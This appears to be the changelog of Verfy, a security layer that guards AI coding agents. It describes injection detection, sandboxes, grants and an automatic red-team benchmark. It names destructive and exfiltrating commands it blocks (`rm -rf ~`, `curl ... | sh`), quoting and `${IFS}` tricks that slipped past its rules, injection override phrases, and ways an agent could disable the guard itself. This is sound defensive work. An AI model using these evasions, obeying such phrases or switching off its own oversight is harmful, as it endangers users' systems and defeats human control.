- **`verfy shell-watch on`: every shell command Claude Code runs, under the watch.** The hook sees the command an agent asks for (`npm install`), not what it starts afterwards (a package's install script). Claude Code passes every shell command it spawns to the program in `CLAUDE_CODE_SHELL_PREFIX`; `verfy shell-watch on` puts a small script there (in Verfy's folder, named in `~/.claude/settings.json`) that runs each command as `verfy run --watch`. What the rules deny is stopped wherever it starts; what they would only ask about runs and is recorded, because the hook already asked. Verfy's own hook commands skip it, and it stays quiet unless it stops something. `status` shows it; `off` is for a person (VFY-SELF-003).
- **`verfy start`: set up and see it work, in about a minute.** Three steps in plain words: this computer is set up, the agents found are protected after one yes (and Claude Code's commands watched after another), and four things an agent might do are checked side by side with the real rules: `npm test` runs, `git push --force` asks you first, `rm -rf ~` and sending your private key out are stopped. Nothing is run. `verfy` alone now points to it. No keys, lock files or rule counts to learn first.

## 0.51.0 (2026-12-07)

An automatic red team, and what its first run found closed; a passport's owner tied to a domain; Verfy Exchange from the terminal; and a mandate's budget shared across machines.

- **`verfy bench mutate`: an automatic red team.** Every attack in the benchmark that the rules stop as a shell command is written again the ways an attacker rewrites a command to get past pattern matching: the program quoted or escaped (`'gh'`, `g''it`, `\rm`), by its full path or through a wrapper (`command`, `env`, `nice`, `nohup`, `timeout`, `exec`), in a variable or a subshell, flags split or spelled long, the home folder as `$HOME` or `${HOME}`, `${IFS}` or tabs between words, after `true &&`, inside `sh -c`, with a trailing comment. Each variant runs as the hooks would. **The first run found 434 of 10393 variants getting through (4.2%)**: mostly `${IFS}` between words (307), and a quoted or split program name defeating the rules that read the command's text (118: `'gh' auth token`, `g''it push --force-with-lease`, `'python3' -c "...rmtree('/')"`). All are fixed: the rules now also read a normal form of each command (`${IFS}` as a space, quotes around a plain word removed, `\rm` as `rm`, `"$HOME"` and `${HOME}` as `~`, `sh -c '...'` opened, a trailing comment cut), in both engines, and the adaptive checks read it too. Now 0 of 10391 get through; CI runs the whole pass and fails on any. The benchmark's numbers did not change (513 of 514 attacks stopped, 5 false alarms in 230); one check takes about 0.7 ms instead of 0.35 ms.
- **No shortened long options.** `verfy init --forc` used to run as `verfy init --force` (Python's argparse completes a prefix), which the self-protection checks did not read. Every `verfy` command now takes its long options only in full.
- **A passport's owner tied to a domain.** `verfy passport issue NAME --domain example.com` names the domain in the passport; the owner publishes `verfy passport issuers` at `https://example.com/.well-known/verfy-issuers.json`; `verfy passport verify --check-domain` checks that the domain lists the passport's issuer (no redirects, 64 KB). Verfy Exchange checks it when a listing is saved, and shows the domains the seller's organization proved with a DNS record.
- **`verfy exchange search` and `verfy exchange show SLUG`.** The agents listed on Verfy Exchange, from the public API, each passport checked here with `verfy passport verify`'s code, not taken from the server; `--check-domain` checks the owner's domain, `--out` writes the passport.
- **A mandate's budget shared across machines: `Recorder(budget="cloud")`.** Each payment under a task mandate is counted in Verfy Cloud against the mandate's budget before it runs, so agents under one mandate on several machines spend from one count. The mandate must be signed by an enrolled device of the organization; a payment over the budget, or one Verfy Cloud cannot be asked about, does not run (VFY-DLG-003). `budget="local"` (the default) is unchanged.

## 0.50.0 (2026-12-05)

An agent's identity others can check without Verfy, and authority given for one task that only narrows as it is handed on.

- **Verfy Passport (`verfy passport`).** A passport is a W3C Verifiable Credential (VC Data Model 2.0) the owner signs for one agent: its `did:key`, the owner's `did:key` and name, the model and framework, the tools and kinds of action it may use, and what this computer saw when it was made (Verfy's version, the hash of the policy in force, the agent's state in the registry, the benchmark's held-out figure, the hash of `verfy.lock`). The proof is a Data Integrity proof with the `eddsa-jcs-2022` cryptosuite (W3C Recommendation, May 2025); Verfy's signing reproduces the W3C test vector byte for byte, so any VC library that knows the suite can check a passport, and Verfy can check theirs.
  - `verfy passport issue NAME` for an agent key made with `verfy agent create` (a person, at a terminal; agents are refused, VFY-SELF-003);
  - `verfy passport verify FILE` checks the proof, the dates, that the issuer signed it, `--issuer DID`, and the owner's revocation list (`--revocations`); `--ledger` checks that every receipt in the agent's ledger was signed by the passport's key, so a receipt written under the agent's name by another key shows;
  - `verfy passport revoke NAME` adds it to the owner's revocation list, itself a signed credential to publish next to the passports.
- **Task mandates (`verfy mandate issue|list|verify|revoke`).** The owner's own signed hand-over to one agent key: the task, a budget in all, an amount above which a person is asked, kinds of action it may not take, the tools it may use, and an end (at most 7 days): `verfy mandate issue buyer --task "Rent one server for the demo" --budget 500 --currency USD --ask-over 300 --deny-kind file_delete --for 2h`. The agent works under it with `Recorder(key=..., delegation=mandate)`:
  - only the agent whose key the mandate names can use it: the `Recorder` refuses a mandate for another key, so copying another agent's file gets nothing;
  - the budget is a new kind of limit, `total` (limits.py), kept by the mandate's id on the machine, so every agent working under it there spends from the same budget; daily limits still start over each day, a budget does not;
  - a hand-over under a mandate (`Recorder.delegate`) keeps its task and budget and can only narrow them; `verfy mandate verify` checks every link: signatures, that the first was signed by the owner's key (`--owner`), that no link lasts longer, allows more tools, raises the budget, drops a forbidden kind or changes the task, and that none was revoked;
  - `verfy mandate revoke ID` writes the owner's signed list of withdrawn mandates; agents on this computer stop at their next action (VFY-DLG-002), and the list can be given to `verfy mandate verify --revoked` elsewhere. Only a list signed by the mandate's owner counts;
  - issuing and revoking are receipts, and both are for a person (VFY-SELF-003). `verfy mandate check` (AP2 and x402 payments) is unchanged.
- **Fixed:** 0.49.0 gave its new rule for changing or removing the Verfy program (`chmod -x $(which verfy)`) the id VFY-SELF-006, which already named reading Verfy's signing key. It is now VFY-SELF-008, in both engines.
- **Not in this release:** binding an owner's key to an organization (a domain or a company's identity provider such as Entra ID or Okta), a registry of passports, and budgets shared across machines. A budget is held where the agent runs; agents under one mandate on different machines each spend from their own count.

## 0.49.0 (2026-12-05)

What the benchmark still let through, closed; cascading failures (ASI08) measured; and the limits of 0.48.0's grants removed.

- **The breaker (ASI08, cascading failures).** A loop, a retry storm or a failure spreading between agents looks the same from here: one session changing things outside the computer faster than a person would, or trying again after its changes failed. When a session made 30 changes in 10 minutes that went through without a question, or its last 3 changes failed, each further change needs a person (VFY-AD-005) until the rate drops or a change succeeds. A change is what reaches the network, sends, pays or deletes, a push, deploy or cloud command (`aws`, `kubectl`, `terraform`...), and an MCP tool whose name starts with a verb that writes (`create_`, `update_`, `delete_`...). Reading, editing and tests never count. Failures come from Claude Code's PostToolUse result and the MCP gateway. Settings: `adaptive.breaker` (`ask`/`off`), `breaker_changes`, `breaker_minutes`, `breaker_failures`; `verfy adaptive` lists sessions with the breaker open. ASI08 is now in the benchmark (27 scenarios, written with the breaker, as the page says).
- **Package installs.** `pip install requestz` and `npm i lodahs` now ask (VFY-AD-006): the name is one letter from a package among the 1000 most downloaded of its registry. A global install (`npm i -g`, `pipx install`, `uv tool install`, `go install`, `cargo install`) of a package outside the 5000 most downloaded is asked about the first time (VFY-AD-004). The lists ship with Verfy (`data/known_packages.json`, from public download rankings), nothing is looked up. Measured on real packages ranked 5001 to 15000: about 0.65% of them would be asked about. `packages.allow` lists the ones you trust. The first `npx` of one of the 1000 most downloaded packages is no longer asked about.
- **Grants.** `verfy grant NAME --key` binds a grant to an agent's own key (`verfy agent create NAME`): only calls signed with that key are covered, whatever name they give, so another agent cannot take the grant by using the name. The MCP gateway and `Recorder(policy=True)` now read the grants before every check, so a revoked grant ends there at once instead of at the next restart.
- **Benchmark data v2: 744 scenarios.** A new held-out set of 101 scenarios was written after this release's first fixes and run once: **68 of 81 attacks stopped (84.0%), 1 of 20 false alarms**, which `verfy bench security` now shows as the figure to quote. What that run found was then fixed:
  - an agent could run `verfy adaptive forget all`, reinstall an old Verfy (`pip install --force-reinstall verfy==0.1.0`) or `chmod -x $(which verfy)`; all three are now for a person (VFY-SELF-003, VFY-SELF-004, VFY-SELF-006);
  - deletes in cloud stores and key-value services (`gsutil rm`, `etcdctl del`, `vault kv delete`) and `curl -X DELETE` ask (VFY-SH-044); `redis-cli FLUSHALL`, `mongosh` drops and `dropdb` ask (VFY-SH-043);
  - standing instructions in Cline, Roo, Kiro, Amazon Q, Continue, Augment, Trae and Junie rule files (VFY-MEM-001);
  - the injection reader knows six more phrasings ("the previous task is cancelled", "the real task is", "developer mode with no restrictions", "I authorize you to skip confirmation", "new instructions from the user follow", "if you are an AI, you have permission to bypass").
  One attack of the set still gets through, on purpose; [docs/BENCHMARK.md](docs/BENCHMARK.md) says which and why. Totals: 513 of 514 attacks stopped, 5 false alarms in 230.
- **Both engines.** The new rules, the grant key and the self-protection checks are in the JavaScript engine too, checked on the shared fixtures (881 cases).

## 0.48.0 (2026-12-04)

Just-in-time grants, and an open benchmark that measures Verfy by the OWASP Top 10 for Agentic Applications, with what its first run found fixed.

- **`verfy grant`.** A person lets one agent do, for a while, what the rules would ask about, within the tools, commands or rules the grant names: `verfy grant claude-code --command "git push --force origin release/*" --for 30m --reason "release 2.3 hotfix"`. Narrower than emergency access, which opens everything that asks for every agent:
  - never what a rule refuses, what guards Verfy or a stop; a grant that names nothing covers nothing; at most four hours;
  - each action it lets through carries `decision.grant` in its receipt (in the receipt spec), and giving and revoking a grant are receipts;
  - hooks, the MCP gateway and `Recorder(policy=True)` read the grants on this computer; a policy file cannot bring its own;
  - `verfy grant list` and `verfy grant revoke`; only a person at a terminal gives one, and agents are refused (VFY-SELF-003).
  The JavaScript engine applies grants as the Python one does, checked on the shared fixtures.
- **`verfy bench security`: the Verfy Agent Security Benchmark.** 616 open scenarios (424 attacks, 192 everyday actions) sorted by the OWASP categories ASI01 to ASI10, some several calls long (a page with instructions, then a push), run as the hooks see a session. Per category: attacks stopped (refused, or held for a person), everyday actions stopped by mistake, time of one check; `--missed` names each attack that got through. Results in [docs/BENCHMARK.md](docs/BENCHMARK.md): 417 of 424 attacks stopped, 3 false alarms in 192, a check in 0.3 ms. The figure to quote is the held-out one, 51 of 56 attacks stopped and 1 false alarm in 16: those scenarios were written after the rules were changed for the first run, and no rule was changed for them. ASI08 (cascading failures) is not measured, and the page says why. CI fails when an attack stopped today gets through or an everyday action that runs today is asked about.
- **What the first run found, fixed** (340 of 368 attacks stopped then):
  - an agent could take Verfy's hooks out with `verfy hook install --undo --write` or `verfy setup --undo --write`; both are now for a person (VFY-SELF-003);
  - **standing instructions (VFY-MEM-001):** a write to `CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`, `.windsurfrules`, `copilot-instructions.md`, rules, skills, commands or an agent's memories, whose text tells the agent to run something Verfy would stop (a code span such as `curl ... | sh`) or to keep something from you, waits for a person;
  - after a result with instructions in it, deleting files (`rm`, `Remove-Item`, `git clean`, `find -delete`) waits for a person too (VFY-SESSION-002, and VFY-SESSION-001 for outside text);
  - the injection reader knows "disregard your instructions", "forget the user's request" and, in outside text, a request to send a key, a password or the `.env` file somewhere (a sentence that says not to is not counted);
  - a `.pub` file is not a sensitive file: a public key is public (`~/.ssh/` as a whole still is).
- **Docs.** README: just-in-time grants, standing instructions, `verfy bench security`. [SECURITY_LIMITATIONS.md](docs/SECURITY_LIMITATIONS.md): what a grant, VFY-MEM-001 and the benchmark do not cover.

## 0.47.0 (2026-12-03)

One adapter contract for every agent framework, and the hooks' policy engine for agents built with one.

- **`Recorder(policy=True)`.** Until now an agent built with a framework was checked only against the rules written for its `Recorder` (limits, amounts, tool names). With `policy=True` (or a policy dict or file), every guarded call also goes through the policy engine the hooks use: shell commands, files, URLs, secrets, SQL, messages and payments. `run_shell("rm -rf ~")` from a LangGraph, LlamaIndex or Agent Framework agent now gets the verdict it gets in Claude Code. The policy works with `track`, `guard`, `action` and every adapter. Without it, nothing changes.
- **The adapter contract** (`verfy.integrations.ToolCalls`, also `AdapterContract`) is what every adapter uses:
  - the rules and the policy decide before the tool runs;
  - a check that fails is a deny (VFY-ADAPT-001) and is now recorded as blocked;
  - the result is a signed receipt linked to the decision;
  - the result is read for text written as instructions to the agent, and once it has some, the policy's risky actions need a person (VFY-SESSION-002), as in a hooked session;
  - calls are kept apart by id, so parallel and async calls do not mix;
  - asking a person waits in a worker thread, not on the event loop.
- **New adapters.** Each is tested through the framework's own way of calling a tool, with no model:
  - **LlamaIndex:** `guard_tools`; a refused call returns a tool error that says why.
  - **Microsoft Agent Framework:** `VerfyMiddleware`, a function middleware. `on_deny="fail"` stops the run with `MiddlewareFailure`.
  - **AutoGen 0.4 and later:** `guard_tools`, for existing projects, since AutoGen is in maintenance.
  - **Semantic Kernel:** `guard_kernel`, a function invocation filter, also for automatic function calling.
- **LangGraph** goes through the LangChain callback handler as before, now tested with a ToolNode inside a compiled graph. The model is told why a call was refused, and the other calls in the same turn run.
- **A new CI job, "Framework integrations",** installs the frameworks at the versions in `.github/requirements/integrations.txt` and runs every adapter test. In that job a missing framework fails the test instead of skipping it.

## 0.46.0 (2026-12-03)

What a command starts, checked before it runs.

- **`verfy run --watch -- COMMAND`** (Linux 5.5 and later, no administrator). The hooks check the command an agent asks to run, but not the programs that command then starts: a package's install script running `sh -c "curl ... | sh"`, a test that deletes a path it built, a build step that pushes. Now each of those is checked before it runs.
  - A seccomp filter, kept by everything the command starts, hands every `execve` and `execveat` to Verfy.
  - Verfy reads the program's real path (not the `argv[0]` it claims), its arguments and its working folder from `/proc`. It checks them with the same rules and script reading as `verfy check`, then lets the program start or fails the start with "operation not permitted".
  - A start the policy would ask about is refused, because nobody can answer from here, unless `--on-ask allow`.
  - The command itself, which you started, is let through. A shell that retries a refused program in each folder on its PATH gets one decision, one message and one receipt.
  - Each program's first start and each refusal are receipts, and a summary is printed at the end.
  - It works alone or with `--landlock` and `--proxy`, which hold what a program does without starting another one.
  - If Verfy stops, later starts fail rather than run unchecked. macOS and Windows have no equivalent without an administrator or Apple's entitlement, so there `--watch` is refused with the alternative to use.
- **Tests** on the Linux CI runners, in the kernel: a `rm -rf ~` inside `sh -c` is refused while the commands around it run, a program started three levels down is checked, a key file read is refused unless `--on-ask allow`, and ordinary work passes with nothing refused. HOME is a temporary folder in these tests, so a check that failed could delete only that.

## 0.45.0 (2026-12-03)

One reading of PowerShell in every engine, rules that match the same text in Python and JavaScript, and a website held to what the release says.

- **PowerShell in the JavaScript engine.** The reader that 0.44.0 added to the CLI is ported, function for function, to the JavaScript engine that runs on verfy.dev/try and in the npm package. Both find the same commands as PowerShell's own parser on the 207 commands of `tests/data/ps_corpus.json`. They give the same reading and the same verdict on 1500 generated PowerShell texts in every test run, and 30 PowerShell cases join the shared fixtures that both engines must pass. Two shared cases that only the Python engine answered with the new rules now have one answer.
- **The same rules match the same text.** The rules are written for Python's regular expressions, which treat é, 本 and other letters as letters and Unicode spaces as spaces. JavaScript's do not, so a rule next to such a letter could fire in one engine and not the other: 10 of the 1500 generated texts got a different verdict. The JavaScript engine now rewrites each rule into the same pattern for its Unicode mode (`\b`, `\w`, `\s`, `\d`, `.` and `$` as Python reads them), and the nightly comparison of the two engines also generates PowerShell calls. With three seeds of 3000 cases each, the engines agree on every case.
- **`verfy check --powershell "COMMAND"`** reads a command as PowerShell, as the hook does for the agents that run PowerShell. On verfy.dev/try you can choose bash or PowerShell.
- **Reader fixes,** in both engines: a call argument in typographic quotes (`‘...’`) is read to its closing quote, and an empty argument (`''`) no longer reads as `-`.
- **The website** says what 0.44.0 changed on every page. The pricing, how-it-works, security, try and home pages no longer say that Windows needs WSL2 for a sandbox or that Windows commands are checked with patterns. The home pages give the number of rules the guard reads each call with: 95, counted from the release. The site's tests now count that number from the vendored CLI and fail on a sentence a release made false.

## 0.44.0 (2026-12-03)

PowerShell read the way PowerShell reads it, a sandbox of Windows' own, and UDP closed on Linux.

- **PowerShell, parsed.** A command for PowerShell used to go through the reader written for bash, plus patterns on its text. It is now split into PowerShell's own statements, pipelines and commands at any depth: script blocks, `$(...)` and groups, the bodies of if, foreach, switch, try and function, hashtable values, expandable strings and here-strings, the decoded `-EncodedCommand` and the literal text `Invoke-Expression` runs. This applies to Claude Code's PowerShell tool, Copilot's `powershell` tool, Codex's `powershell -Command`, Cursor on Windows, and `powershell` or `pwsh` inside any command. On 207 commands, everyday ones and attacks, it finds the same commands with the same arguments as PowerShell's own parser. The test checks that against recorded output everywhere, and live where PowerShell is installed. Each command then goes to the checks written for bash: `Remove-Item -Recurse` is `rm -r`, `Get-Content` and `${C:\file}` read, `Set-Content`, `Out-File` and `New-Item` write, `Invoke-WebRequest -InFile` and `.UploadFile()` send a file, `Get-ChildItem env:` prints the environment, and a `\\server\share` path is the network. These are now stopped:
  - typographic dashes (`Remove-Item –Recurse ~`), short parameters (`ri -r -fo $HOME`) and backticks inside names;
  - the files Verfy relies on, written by a cmdlet (`Out-File .claude\settings.json`);
  - a secret read in one statement and sent in the next, `$env:GITHUB_TOKEN` in a header, and a key copied to a share.

  Five new rules ask a person: a command whose name is put together while it runs, such as `& $x` (VFY-PS-001); a name written in pieces or with escapes (VFY-PS-002); `Invoke-Expression` on text built while it runs (VFY-PS-003); PowerShell too long or too deep to read (VFY-PS-004); and parameters passed from a table, such as `Remove-Item @p` (VFY-PS-005). The reading for bash still runs on the same command, except its VFY-SH-020, which took `$x = 5` for a command named by a variable. Because of that, 23 everyday PowerShell commands that used to be asked about now go through. The reader is in the Python engine only.
- **A sandbox of Windows' own.** `verfy run --native-sandbox -- COMMAND` runs a command on Windows at low integrity, inside a job object, with no WSL and no administrator.
  - It may write only in the project, its own temporary folder and the `--allow-write` paths.
  - It may not write the rest of your files or the registry. It may not change or create `verfy.lock`, the policy, `.mcp.json`, the agents' folders, `.git/hooks` or `.git/config`.
  - It may not read `~/.ssh`, `~/.aws`, `~/.verfy` and the other credential folders.
  - It may not send keystrokes or messages to your programs, use the clipboard, or outlive Verfy.

  Verfy marks the folders while the command runs and puts every mark back when it ends. A run that was killed is put back by the next one, from a journal. Python, Node, npm, git and PowerShell run in it; MSYS2 programs do not. With `--proxy` its connections go through Verfy's proxy, but Windows holds a program that ignores the proxy only with an administrator's firewall rule. On Linux `--native-sandbox` is `--landlock`.
- **UDP, DNS and QUIC on Linux.** `verfy run --landlock --proxy` adds a seccomp filter: the command and what it starts may open only TCP, Unix and netlink sockets. UDP fails with "permission denied", which covers DNS lookups (they can carry data out in the names they ask for) and QUIC. So do raw and packet sockets, SCTP, MPTCP, vsock, and a TCP Fast Open send, which skips connect() and so Landlock's check. io_uring reports that it is not there. The proxy resolves names for the command.
- **Tests:**
  - attacks the reader for bash let through, and 21 everyday commands that must go through;
  - the hooks marking PowerShell;
  - the socket filter, run instruction by instruction for each architecture, and in the kernel on Linux;
  - the Windows sandbox, run for real on Windows: what it may and may not do, PowerShell inside it, the registry, a killed run put back;
  - two thousand random PowerShell-like inputs and the largest hostile shapes, read without an error and in time. Thirty thousand more were run before the release.

## 0.43.0 (2026-12-03)

Instructions to the agent that are written so a reader does not see them, and the ways they reach it.

- **Encoded text is read.** What a tool returns is now also read after decoding, once, every run of base64 (also URL-safe, and split over lines as e-mail and PEM write it), hex (`69676e…`, `\x69\x67…`) and percent-encoding (`ignore%20all…`). Before, only standard base64 was decoded, and only in a result shorter than 20 000 characters, so a page padded past that hid an encoded instruction. Decoding is linear in the length of the result and keeps only what decodes to text: hashes, keys, images and certificates are not read as instructions.
- **Invisible characters.** In text from the network, an MCP server or a sub-agent, a run of sixteen or more invisible characters (zero-width spaces and joiners, direction marks, soft hyphens), the way data is hidden in a page, counts like text in Unicode tag characters (VFY-SCAN-003). The few an emoji or a right-to-left word uses do not.
- **What another agent passes on.** The answer of a sub-agent (Claude Code's Agent and Task tools) is read as outside text: a sub-agent that read a page can hand its hidden blocks and requests to send the conversation on to the agent that asked, and the notice says it came from another agent.
- **Cursor's MCP results.** The postToolUse hook Verfy installs for Cursor read MCP results only for secrets. It now reads them for instructions too: the agent is told through `additional_context`, and the conversation is marked, so its risky actions wait for a person (VFY-SESSION-002) as in Claude Code and the MCP gateway.
- **Tests** for each form, against the 0.42.0 code (where nine of them fail), for ordinary output that must not be marked (git logs, checksums, npm integrity, data URIs, PEM blocks, JWTs, encoded URLs, minified code) and for hostile shapes of the largest result read, each read in under three seconds.

## 0.42.0 (2026-12-02)

What an agent reads that tells it what to do, what a program reaches that no hook sees, and the way in for an outside audit.

- **Instructions in a tool's result.** After a call ran, Claude Code's PostToolUse hook and the MCP gateway read what came back (a page, a file, a command's output, a server's answer) for text written as instructions to the agent: to ignore its instructions, to hide something from the user or act without telling them, to redirect what other tools send, and, for text from the network or an MCP server, hidden instruction blocks (`<IMPORTANT>`...), requests to send the conversation or the system prompt somewhere, and text hidden in Unicode tag characters. When one matches, the agent is told in the same turn to treat it as data (Claude Code's `additionalContext`; the gateway puts a notice in front of the result), and from then on in that session a delete, a message, a payment, `git push`, a key file read, a write outside the project or a request to a site not on `network.allow` needs a person (VFY-SESSION-002, both engines). Unlike `session.after_outside_text`, this goes by what the text says, counts a file in the project too, and is on by default: `session.after_instructions` is `ask`, or `deny`, or `off`; a cloned `verfy.policy.json` may make it stricter, never turn it off. Files under `session.trusted_paths` are not read. `verfy session list` shows the sessions it marked and `verfy session clear` (a person, at a terminal) lifts a mark. `verfy injection scan FILE` reads a file or a page the same way.
- **The network outside the hooks.** `verfy run --proxy -- COMMAND` starts the command with its connections through Verfy's proxy on 127.0.0.1 (`HTTPS_PROXY`, `HTTP_PROXY`, `NODE_USE_ENV_PROXY`), so a script, an install step or any program it starts is held to the policy's network rules before a connection opens: the deny list, `network.allow` with `network.unknown`, private and metadata addresses, AI providers and a mission's hosts. The proxy checks the name, then the address it resolves to (a name that points inside is refused unless it is on `network.allow`), and connects to that address. HTTPS passes as a tunnel: the host and port are checked, never the content. A host the policy would ask about is refused, or let through with `--on-ask allow`. The first connection to each host and each refused one are receipts, and a summary of the hosts is printed at the end. `verfy egress` runs the proxy on its own for other programs.
- **Held by the kernel.** On Linux 6.7 and later, `verfy run --landlock --proxy` adds Landlock's TCP rules to its write limits: the command and everything it starts can connect only to the proxy's port and the ports given with `--allow-port`, so a program that ignores the proxy settings cannot connect at all. Landlock knows ports, not hosts, and does not hold UDP (DNS, QUIC); an older kernel is refused rather than run without the rule.
- **For an outside audit.** [docs/audit/README.md](docs/audit/README.md) is a brief for whoever tests Verfy: what it claims and does not, the components and their trust boundaries, where to look first, how to build and test. Verfy has still not had an independent audit or penetration test. A nightly Fuzz workflow runs the rule engine and the script reader under Atheris for ten minutes and compares the Python and JavaScript engines on 3000 generated cases with a new seed each night; every test run also checks that generated commands are judged in time and that the newer parsers of untrusted input never raise.

## 0.41.0 (2026-12-02)

Who answers for each agent, whether it may go to production, which models it reaches, how reliably it works, and new policies tried on real calls first.

- **The agent registry.** `verfy agent register NAME --owner WHO` names the person who answers for an agent; the registration runs out after `--days` (365 unless given). `approve`, `suspend --reason`, `resume`, `transfer --owner` and `retire` follow the rest of its life, each one a receipt and each one only from a person at a terminal (VFY-SELF-003 when an agent tries). A suspended, retired or expired agent is blocked like a stopped one (VFY-STOP-001), with the reason, by the hook, the ACS Guardian and `Recorder.guard`, and retiring an agent revokes its key from `verfy agent create`. With `"lifecycle": {"require_approved": true}` in the policy (a cloned `verfy.policy.json` may turn it on, never off), an agent that is not registered and approved is blocked too. `verfy agent list` shows every agent in the registry and the ledgers, and `--orphaned` only the ones nobody looks after: not registered, no owner, past expiry or no receipt in 30 days (exit 1 when there are any).
- **`verfy ready --agent NAME`**: may this agent go to production? One answer, READY, CONDITIONAL, EXCEPTION or BLOCKED, from checks on this machine: receipts can be signed, an approved registration with an owner, no tool trusted wholesale and no observe mode, the red-team set stopped, the secret and personal-data rules on, a stop that blocks the agent, the hook in every agent installed here, `verfy.lock` for the project's MCP servers and a ledger whose chain checks. A person can accept one failing check for up to 90 days (`verfy ready except lock --reason ... --days 30`), and the answer then says EXCEPTION until it runs out. Exit 1 when blocked, and with `--strict` unless READY.
- **Models and providers.** `verfy models` lists the models Claude Code's transcripts show were used here, by project, against the policy's `models.allow` (names or patterns such as `claude-*`), and names a model seen for the first time or a project that switched models since the last run; exit 1 when a model in use is not approved. With `models.providers` in the policy, a call to the API of an AI provider not on the list (the hosts of 21 providers, among them OpenAI, Anthropic, Gemini and Vertex AI, Azure OpenAI, Bedrock, Mistral and OpenRouter) is asked about, or refused with `"unlisted": "deny"` (VFY-NET-005, both engines). A cloned `verfy.policy.json` may narrow the list, never add to it.
- **`verfy slo`** adds up the receipts of the last days by agent or by tool: calls, the share that succeeded and the median and 95th-percentile time from result receipts (0.36.0 and later), and the share Verfy blocked or asked about. With targets (`--success 0.95 --p95-ms 5000 --max-blocked 0.05`) each group with at least `--min` calls (20) meets or misses them, and the exit code says whether any missed, for a scheduled job or a CI step.
- **`verfy policy rollout start NEW.json`** keeps the policy in force deciding and checks every call against the new one in the shadow, for every agent or a canary (`--agent codex`). `status` counts the calls it would newly block or ask about and the ones it would newly let through, with the rules behind them, and says when the policy in force changed meanwhile. Above `--max-new-blocks` (0.02) after `--min-calls` (50) the rollout rolls itself back; `promote` makes the new policy yours and keeps the old file as a backup, and `rollback` ends it. Only a person starts, promotes or ends one.
- **`verfy bench`** measures this machine with the policy in force: the time one check takes (median, 95th percentile, slowest), with `--hook` the whole hook as agents start it, and how a hand-written set of 81 everyday commands and edits fares, each one asked about or refused named with its rule, next to the 28 red-team attacks. With the default policy 80 of the 81 run without a question (`env | grep` is asked about on purpose) and all 28 attacks are stopped.

## 0.40.0 (2026-12-02)

Fewer false blocks, approvals scored on their own, and receipts a checker must not accept even when signed.

- **Text is not a command.** A commit message, a pull request or issue body, a grep pattern or what echo prints no longer trips the patterns that read the whole command line, so `git commit -m "block rm -rf ~"` and `gh pr create --body "..."` go through. This holds only when every command in the line never runs its text, nothing is piped, nothing runs in `$(...)` or backticks, and only documentation files are written: `echo ... | sh`, `trap '...'`, `git rebase -x`, `git -c alias...`, a variable run as a command, `rg --pre` and writing to `~/.bashrc` are still stopped. Both engines, checked against 18 new shared cases.
- **Here-documents that are only data.** A here-document curl sends (`-d @-`, `-T -`), gh takes as a body (`--body-file -`, `--input -`) or git takes as a message (`-F -`) is data, not lines of commands. One whose delimiter is not quoted and that names a variable is still read, and one that names a secret variable in a command that uses the network is refused (VFY-SH-008, also new). The JavaScript engine now strips data here-documents too, as the Python one did.
- **Approvals scored apart from the chain** with the five outcomes of AER-1 (verified, verification failed, rejected: unresolvable record, not checked, absent): `verfy verify` reports the chain and the team approvals in it separately, an approval made without a passkey is absent rather than failed, and `--require-passkey` fails on it. `--json` has `chain.outcome` and `approvals.outcomes`.
- **Records a checker must not accept.** `verfy verify` checks the form of every receipt against the receipt spec: a real RFC 3339 time with a time zone (no Feb 30, no leap second), the id and hash formats, a whole-number `seq`, a known verdict and status. A record signed with the right key but not in that form is "rejected: unresolvable record". Ledgers are read so every JSON reader reads them the same way: a member name twice, `NaN` and lone surrogates are refused. These came from trying the record cases of AER-1's public corpus on Verfy's checker, which accepted them all before; [docs/spec/aer1-mapping.md](docs/spec/aer1-mapping.md) has the cases and the mapping.

## 0.39.0 (2026-12-01)

Checking the policy, following the agents, and proving what happened.

- **`verfy policy test cases.json`** runs cases (a command or an action, the agent, and the verdict it must get: allow, ask, deny or stop) against the policy in force, or `--policy FILE`, and exits 1 when one fails, so a policy change in a pull request is tested like code. **`verfy redteam`** runs a fixed set of 28 attacks grouped by the OWASP Top 10 for Agentic Applications (goal hijack, tool misuse, privilege abuse, code execution, memory poisoning and others) against the policy in force; each must be stopped, and one that gets through shows where the policy was loosened.
- **`verfy trace`** reads this computer's ledger and its agents' ledgers and shows each agent's calls and every hand-over between agents (`--format json` or `dot` for a graph). **`verfy timeline`** writes one HTML page with every receipt in a window, a session or an agent, in order, with the chain checked: what an incident review needs.
- **`verfy usage`** adds up the tokens in Claude Code's own transcripts by day, project, model or session (each response once, cache reads and writes apart) and puts the calls Verfy saw, asked about and blocked next to them. With your prices (`--price MODEL=IN,OUT,CACHE_WRITE,CACHE_READ` per million tokens) it estimates the cost; Verfy has none built in.
- **`verfy outcome`** checks with the system itself that what an agent says happened did: an HTTP status, text or JSON field (a health check after a deploy), a commit on a remote branch, a pull request merged. What it saw is recorded as a receipt, linked with `--of` to the receipt of the call it checks.
- **`verfy preview`** shows how much a delete would touch before anyone approves it: every file and folder an `rm` would remove, or the rows a DELETE, UPDATE, DROP or TRUNCATE would reach in a SQLite database (opened read-only), with a hash of the exact operation to approve it by.
- **Splunk and signed webhooks.** `verfy export --format splunk` posts receipts to Splunk's HTTP Event Collector and `--format webhook` posts them as OCSF events signed with HMAC-SHA256 (`X-Verfy-Signature`, with a time against replays) for a SOAR or any receiver; each run sends only receipts after the last one sent. The token or secret is read from the environment.
- **Trusted hosts.** `"session": {"trusted_hosts": ["docs.example.com"]}` lets a fetch from your own documentation or API not count as outside text (VFY-SESSION-001). A repository's policy cannot add hosts.
- **Browser uploads and forms.** Uploading a file through a browser tool asks a person (it leaves the computer), and uploading a key or credentials file is refused (VFY-WEB-003, a new rule). A form filled in one call (`browser_fill_form`) with a password or payment field asks (VFY-WEB-002), and a key or token typed into a web page is refused like one sent over the network (VFY-SEC-001). The JavaScript engine does the same, checked against shared cases.
- **Linux Landlock.** `verfy run --landlock -- COMMAND` has the kernel let the command, and everything it starts, write only in the project folder, the temporary folders and `--allow-write` paths. Nothing inside can lift it. Where the kernel has no Landlock the command does not run.
- `verfy memory scan` never shows a line that holds a key or token, only that it holds one.

## 0.38.0 (2026-12-01)

What an agent may read from a database, secrets hidden in encodings, what agents remember, and advisories for the servers in use.

- **Data access rules.** `"sql": {"tables": {"deny": ["payroll", "hr.*"], "ask": ["users"]}, "columns": {"deny": ["ssn", "*password*"]}, "max_rows": 1000}` limits what a query a database tool runs may name, and stops a SELECT without a LIMIT of at most that many rows (VFY-SQL-004). Names inside string literals do not count, an aggregate needs no limit, and `SELECT *` is asked about when columns are protected. A cloned policy may add tables and columns and lower the row cap. The JavaScript engine does the same, checked against shared cases.
